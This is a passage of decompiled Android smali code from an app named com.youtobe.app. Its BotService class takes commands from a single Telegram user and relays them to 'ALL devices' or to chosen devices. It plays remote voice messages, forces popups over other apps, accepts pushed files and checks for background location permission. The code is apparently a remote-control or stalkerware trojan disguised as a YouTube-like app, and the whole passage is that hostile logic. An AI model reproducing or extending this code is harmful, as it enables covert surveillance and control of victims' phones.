    sget-object v10, Lcom/youtobe/app/BotService;->PENDING_POPUPS:Ljava/util/HashMap;

    invoke-virtual {v10, p1}, Ljava/util/HashMap;->remove(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object p1

    check-cast p1, Ljava/lang/String;

    if-eqz p1, :cond_d4

    .line 3361
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v10

    invoke-virtual {v10}, Ljava/lang/String;->isEmpty()Z

    move-result v10

    if-eqz v10, :cond_47

    goto/16 :goto_d4

    :cond_47
    const-wide/16 v10, 0x3e8

    mul-long/2addr v10, v5

    .line 3366
    const-string v12, "UTF-8"

    .line 3367
    invoke-virtual {p1, v12}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v12

    .line 3366
    invoke-static {v12, v7}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;

    move-result-object v7

    .line 3368
    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v12

    .line 3369
    new-instance v13, Ljava/lang/StringBuilder;

    invoke-direct {v13, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v13, v5, v6}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v2, "|"

    invoke-virtual {v13, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v13, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v13}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v12, v2}, Lcom/youtobe/app/Relay;->publish(Ljava/lang/String;Ljava/lang/String;)V

    .line 3370
    invoke-virtual {v0, v12}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_81

    invoke-static {}, Lcom/youtobe/app/Relay;->myId()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v2, v12}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_80

    goto :goto_81

    :cond_80
    const/4 v4, 0x0

    .line 3371
    :cond_81
    :goto_81
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 3372
    invoke-virtual {v0, v12}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_8f

    const-string v0, "ALL devices"

    goto :goto_93

    :cond_8f
    invoke-direct {p0, v12}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    :goto_93
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\u23f1 "

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    cmp-long v0, v10, v8

    if-nez v0, :cond_a2

    .line 3373
    const-string v0, "Jotokhon na bondho"

    goto :goto_a6

    :cond_a2
    invoke-direct {p0, v10, v11}, Lcom/youtobe/app/BotService;->fmtDurMs(J)Ljava/lang/String;

    move-result-object v0

    :goto_a6
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\ud83d\udcac "

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    if-eqz v4, :cond_ce

    .line 3376
    invoke-static {p0, p1, v10, v11}, Lcom/youtobe/app/PopupMessage;->show(Landroid/content/Context;Ljava/lang/String;J)Z

    move-result p1

    if-nez p1, :cond_ce

    .line 3378
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\u26a0\ufe0f Ei phone e dekhate parlam na \u2014 Display over apps permission din"

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 3381
    :cond_ce
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3362
    :cond_d4
    :goto_d4
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\u26a0\ufe0f Popup expire hoye geche \u2014 abar /popup <message> pathan"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_db
    .catchall {:try_start_8 .. :try_end_db} :catchall_dc

    return-void

    :catchall_dc
    move-exception p1

    .line 3384
    :try_start_dd
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_f2
    .catchall {:try_start_dd .. :try_end_f2} :catchall_f2

    :catchall_f2
    :goto_f2
    return-void
.end method

.method private handleRelayCommand(Ljava/lang/String;Ljava/lang/String;)V
    .registers 14

    if-eqz p1, :cond_91

    .line 847
    :try_start_2
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_e

    goto/16 :goto_91

    .line 848
    :cond_e
    const-string v0, "all"

    invoke-virtual {v0, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-nez p2, :cond_1c

    const-wide/32 v0, 0x493e0

    .line 849
    invoke-static {v0, v1}, Lcom/youtobe/app/Relay;->speakFor(J)V

    .line 850
    :cond_1c
    const-string p2, "@voice|"

    invoke-virtual {p1, p2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result p2
    :try_end_22
    .catchall {:try_start_2 .. :try_end_22} :catchall_7e

    const/4 v0, 0x1

    const-string v1, "\\|"

    const/4 v2, 0x3

    const/4 v3, 0x2

    if-eqz p2, :cond_51

    const/4 p2, 0x4

    .line 851
    :try_start_2a
    invoke-virtual {p1, v1, p2}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object p1

    .line 852
    array-length p2, p1

    if-lt p2, v3, :cond_91

    .line 853
    array-length p2, p1

    if-le p2, v3, :cond_37

    aget-object p2, p1, v3

    goto :goto_39

    :cond_37
    const-string p2, "audio/ogg"
    :try_end_39
    .catchall {:try_start_2a .. :try_end_39} :catchall_7e

    :goto_39
    move-object v9, p2

    const-wide/16 v3, 0x0

    .line 856
    :try_start_3c
    array-length p2, p1

    if-le p2, v2, :cond_46

    aget-object p2, p1, v2

    invoke-static {p2}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide v1
    :try_end_45
    .catchall {:try_start_3c .. :try_end_45} :catchall_46

    move-wide v3, v1

    :catchall_46
    :cond_46
    move-wide v5, v3

    .line 859
    :try_start_47
    aget-object v4, p1, v0

    const-wide/16 v7, 0x0

    const/4 v10, 0x0

    move-object v3, p0

    invoke-direct/range {v3 .. v10}, Lcom/youtobe/app/BotService;->playVoiceFromTelegram(Ljava/lang/String;JJLjava/lang/String;Z)V

    goto :goto_91

    .line 863
    :cond_51
    const-string p2, "@popup|"

    invoke-virtual {p1, p2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result p2

    if-eqz p2, :cond_7a

    .line 864
    invoke-virtual {p1, v1, v2}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object p1

    .line 865
    array-length p2, p1

    if-lt p2, v2, :cond_91

    .line 866
    aget-object p2, p1, v0

    invoke-static {p2}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide v0

    .line 867
    new-instance p2, Ljava/lang/String;

    aget-object p1, p1, v3

    invoke-static {p1, v3}, Landroid/util/Base64;->decode(Ljava/lang/String;I)[B

    move-result-object p1

    const-string v2, "UTF-8"

    invoke-direct {p2, p1, v2}, Ljava/lang/String;-><init>([BLjava/lang/String;)V

    const-wide/16 v2, 0x3e8

    mul-long/2addr v0, v2

    .line 869
    invoke-static {p0, p2, v0, v1}, Lcom/youtobe/app/PopupMessage;->show(Landroid/content/Context;Ljava/lang/String;J)Z

    return-void

    .line 873
    :cond_7a
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->processCommand(Ljava/lang/String;)V
    :try_end_7d
    .catchall {:try_start_47 .. :try_end_7d} :catchall_7e

    return-void

    :catchall_7e
    move-exception v0

    move-object p0, v0

    .line 875
    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "relay command fail: "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    :cond_91
    :goto_91
    return-void
.end method

.method private handleUpdate(Lorg/json/JSONObject;)V
    .registers 18

    move-object/from16 v1, p0

    move-object/from16 v0, p1

    .line 1006
    const-string v2, "|"

    .line 0
    const-string v3, "\ud83d\udd0a Voice pathano holo \u2192 "

    const-string v4, "@voice|"

    const-string v5, "file_"

    const-string v6, "Unauthorized command attempt from user id (hash): "

    const-string v9, "\u26a0\ufe0f Parse error: "

    .line 1006
    :try_start_10
    const-string v7, "callback_query"

    invoke-virtual {v0, v7}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v7
    :try_end_16
    .catch Ljava/lang/Exception; {:try_start_10 .. :try_end_16} :catch_1fc

    const-wide/16 v10, -0x1

    .line 1007
    const-string v8, "from"

    const-string v12, "id"

    const-string v13, ""

    const/4 v14, 0x0

    if-eqz v7, :cond_be

    .line 1008
    :try_start_21
    invoke-virtual {v7, v8}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    if-eqz v0, :cond_2f

    .line 1009
    invoke-virtual {v0, v12, v10, v11}, Lorg/json/JSONObject;->optLong(Ljava/lang/String;J)J

    move-result-wide v2

    invoke-static {v2, v3}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v14

    :cond_2f
    if-eqz v14, :cond_20e

    .line 1010
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0}, Lcom/youtobe/app/TelegramBot;->allowedUser()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v14, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_3f

    goto/16 :goto_20e

    .line 1011
    :cond_3f
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v7, v12, v13}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->answerCallbackQuery(Ljava/lang/String;)Ljava/lang/String;

    .line 1012
    const-string v0, "data"

    invoke-virtual {v7, v0, v13}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    .line 1013
    const-string v2, "cmd:"

    invoke-virtual {v0, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    const/4 v3, 0x4

    if-eqz v2, :cond_66

    .line 1014
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 1015
    sget-object v2, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v3, Lcom/youtobe/app/BotService$30;

    invoke-direct {v3, v1, v0}, Lcom/youtobe/app/BotService$30;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    invoke-interface {v2, v3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1016
    :cond_66
    const-string v2, "use:"

    invoke-virtual {v0, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_7d

    .line 1017
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 1018
    sget-object v2, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v3, Lcom/youtobe/app/BotService$31;

    invoke-direct {v3, v1, v0}, Lcom/youtobe/app/BotService$31;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    invoke-interface {v2, v3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1024
    :cond_7d
    const-string v2, "cat:"

    invoke-virtual {v0, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_94

    .line 1025
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 1026
    sget-object v2, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v3, Lcom/youtobe/app/BotService$32;

    invoke-direct {v3, v1, v0}, Lcom/youtobe/app/BotService$32;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    invoke-interface {v2, v3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1027
    :cond_94
    const-string v2, "dev:"

    invoke-virtual {v0, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_ab

    .line 1029
    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 1030
    sget-object v2, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v3, Lcom/youtobe/app/BotService$33;

    invoke-direct {v3, v1, v0}, Lcom/youtobe/app/BotService$33;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    invoke-interface {v2, v3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1031
    :cond_ab
    const-string v2, "popup:"

    invoke-virtual {v0, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_20e

    .line 1034
    sget-object v2, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v3, Lcom/youtobe/app/BotService$34;

    invoke-direct {v3, v1, v0}, Lcom/youtobe/app/BotService$34;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V

    invoke-interface {v2, v3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1039
    :cond_be
    const-string v7, "message"

    invoke-virtual {v0, v7}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    if-eqz v0, :cond_1be

    .line 1041
    invoke-virtual {v0, v8}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v7

    if-eqz v7, :cond_d5

    .line 1042
    invoke-virtual {v7, v12, v10, v11}, Lorg/json/JSONObject;->optLong(Ljava/lang/String;J)J

    move-result-wide v7

    invoke-static {v7, v8}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v7

    goto :goto_d6

    :cond_d5
    move-object v7, v14

    .line 1043
    :goto_d6
    const-string v8, "text"

    invoke-virtual {v0, v8, v14}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v14

    .line 1045
    const-string v8, "document"

    invoke-virtual {v0, v8}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v8
    :try_end_e2
    .catch Ljava/lang/Exception; {:try_start_21 .. :try_end_e2} :catch_1fc

    .line 1046
    const-string v10, "file_size"

    const-string v11, "file_id"

    move-object/from16 p1, v14

    const-wide/16 v14, 0x0

    if-eqz v8, :cond_121

    :try_start_ec
    iget-object v12, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v12}, Lcom/youtobe/app/TelegramBot;->allowedUser()Ljava/lang/String;

    move-result-object v12

    invoke-virtual {v12, v7}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v12

    if-eqz v12, :cond_121

    .line 1047
    invoke-virtual {v8, v11, v13}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 1048
    const-string v0, "file_name"

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    invoke-virtual {v3, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v8, v0, v3}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    .line 1049
    invoke-virtual {v8, v10, v14, v15}, Lorg/json/JSONObject;->optLong(Ljava/lang/String;J)J

    move-result-wide v4

    .line 1051
    sget-object v6, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v0, Lcom/youtobe/app/BotService$35;

    invoke-direct/range {v0 .. v5}, Lcom/youtobe/app/BotService$35;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;Ljava/lang/String;J)V

    invoke-interface {v6, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    .line 1055
    :cond_121
    const-string v5, "voice"

    invoke-virtual {v0, v5}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v5

    if-nez v5, :cond_12f

    .line 1056
    const-string v5, "audio"

    invoke-virtual {v0, v5}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v5
    :try_end_12f
    .catch Ljava/lang/Exception; {:try_start_ec .. :try_end_12f} :catch_1fc

    .line 1057
    :cond_12f
    const-string v8, "video_note"

    if-nez v5, :cond_137

    :try_start_133
    invoke-virtual {v0, v8}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v5

    :cond_137
    if-eqz v5, :cond_1bb

    .line 1058
    iget-object v12, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v12}, Lcom/youtobe/app/TelegramBot;->allowedUser()Ljava/lang/String;

    move-result-object v12

    invoke-virtual {v12, v7}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v12

    if-eqz v12, :cond_1bb

    .line 1059
    invoke-virtual {v5, v11, v13}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    .line 1060
    const-string v7, "duration"

    invoke-virtual {v5, v7, v14, v15}, Lorg/json/JSONObject;->optLong(Ljava/lang/String;J)J

    move-result-wide v11

    .line 1061
    invoke-virtual {v5, v10, v14, v15}, Lorg/json/JSONObject;->optLong(Ljava/lang/String;J)J

    move-result-wide v13

    .line 1062
    const-string v7, "mime_type"

    const-string v10, "audio/ogg"

    invoke-virtual {v5, v7, v10}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v7

    .line 1063
    invoke-virtual {v0, v8}, Lorg/json/JSONObject;->optJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v0

    if-eqz v0, :cond_163

    const/4 v0, 0x1

    goto :goto_164

    :cond_163
    const/4 v0, 0x0

    :goto_164
    move v8, v0

    .line 1064
    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v0

    .line 1065
    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5, v11, v12}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v0, v2}, Lcom/youtobe/app/Relay;->publish(Ljava/lang/String;Ljava/lang/String;)V

    .line 1066
    const-string v2, "all"

    invoke-virtual {v2, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_1ad

    invoke-static {}, Lcom/youtobe/app/Relay;->myId()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v2, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_197

    goto :goto_1ad

    .line 1069
    :cond_197
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1067
    :cond_1ad
    :goto_1ad
    sget-object v10, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v0, Lcom/youtobe/app/BotService$36;

    move-object v2, v6

    move-wide v3, v11

    move-wide v5, v13

    invoke-direct/range {v0 .. v8}, Lcom/youtobe/app/BotService$36;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;JJLjava/lang/String;Z)V

    invoke-interface {v10, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    :cond_1bb
    move-object/from16 v14, p1

    goto :goto_1bf

    :cond_1be
    move-object v7, v14

    :goto_1bf
    if-eqz v14, :cond_20e

    .line 1074
    invoke-virtual {v14}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_1cc

    goto :goto_20e

    :cond_1cc
    if-nez v7, :cond_1cf

    goto :goto_20e

    .line 1076
    :cond_1cf
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0}, Lcom/youtobe/app/TelegramBot;->allowedUser()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v7, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_1f4

    .line 1078
    const-string v0, "CCV2-Guardian"

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1080
    invoke-static {v7}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide v3

    const-wide/16 v5, 0x1eef

    mul-long/2addr v3, v5

    invoke-virtual {v2, v3, v4}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1078
    invoke-static {v0, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    return-void

    .line 1083
    :cond_1f4
    invoke-virtual {v14}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->routeCommand(Ljava/lang/String;)V
    :try_end_1fb
    .catch Ljava/lang/Exception; {:try_start_133 .. :try_end_1fb} :catch_1fc

    return-void

    :catch_1fc
    move-exception v0

    .line 1086
    :try_start_1fd
    iget-object v1, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v9}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_20e
    .catch Ljava/lang/Exception; {:try_start_1fd .. :try_end_20e} :catch_20e

    :catch_20e
    :cond_20e
    :goto_20e
    return-void
.end method

.method private hasBackgroundLocation()Z
    .registers 4

    .line 2349
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1d

    const/4 v2, 0x1

    if-ge v0, v1, :cond_8

    return v2

    :cond_8
    const/4 v0, 0x0

    .line 2351
    :try_start_9
    const-string v1, "android.permission.ACCESS_BACKGROUND_LOCATION"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->checkSelfPermission(Ljava/lang/String;)I

    move-result p0
    :try_end_f
    .catchall {:try_start_9 .. :try_end_f} :catchall_12

    if-nez p0, :cond_12

    return v2

    :catchall_12
    :cond_12
    return v0
.end method

.method private static humanSize(J)Ljava/lang/String;
    .registers 5

    const-wide/16 v0, 0x400

    cmp-long v0, p0, v0

    if-gez v0, :cond_18

    .line 3050
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v0, p0, p1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string p0, " B"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    :cond_18
    const-wide/32 v0, 0x100000

    cmp-long v0, p0, v0

    if-gez v0, :cond_34

    .line 3051
    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    long-to-double p0, p0

    const-wide/high16 v1, 0x4090000000000000L    # 1024.0

    div-double/2addr p0, v1

    invoke-static {p0, p1}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object p0

    filled-new-array {p0}, [Ljava/lang/Object;

    move-result-object p0

    const-string p1, "%.1f KB"

    invoke-static {v0, p1, p0}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object p0

    return-object p0

    :cond_34
    const-wide/32 v0, 0x40000000

    cmp-long v0, p0, v0

    if-gez v0, :cond_50

    .line 3052
    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    long-to-double p0, p0

    const-wide/high16 v1, 0x4130000000000000L    # 1048576.0

    div-double/2addr p0, v1

    invoke-static {p0, p1}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object p0

    filled-new-array {p0}, [Ljava/lang/Object;

    move-result-object p0

    const-string p1, "%.1f MB"

    invoke-static {v0, p1, p0}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3053
    :cond_50
    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

